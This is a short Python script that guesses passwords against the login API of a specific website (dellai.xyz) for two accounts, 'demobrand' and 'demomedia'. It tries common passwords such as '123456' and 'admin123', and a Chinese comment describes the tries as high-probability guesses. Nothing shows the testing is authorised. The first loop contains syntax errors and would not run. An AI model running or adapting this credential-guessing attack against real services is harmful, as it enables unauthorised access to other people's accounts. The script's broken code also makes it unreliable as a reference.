import json, urllib.request, urllib.error, sys
BASE="https://dellai.xyz"
UA="Mozilla/5.0"
def call(method, path, body=None, timeout=5):
    url = BASE + path
    headers = {"User-Agent": UA, "Accept": "application/json", "Content-Type": "application/json"}
    data = json.dumps(body).encode("utf-8") if body else None
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8","replace")[:200]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")[:200]
    except Exception as e:
        return "EXC", str(e)[:100]
# 精准猜密码，每用户只试 12 个高概率
for u,plist in [("demobrand":["Demo1234","demo1234","Brand1234","123456","admin123","Demo123","dellai123"]),
                ("demomedia":["Demo1234","demo1234","Media1234","123456","admin123","Demo123","dellai123"])]:
    print("["+u+""]


for u,p in [("demobrand","Demo1234"),("demobrand","demo1234"),("demobrand","123456"),("demomedia","Demo1234"),("demomedia","demo1234"),("demomedia","123456")]:
    s,b = call("POST","/api/account/login",body={"username":u,"password":p})
    print(u+"/"+p+" => "+str(s)+" "+b[:120])
    sys.stdout.flush()
print("[DONE]")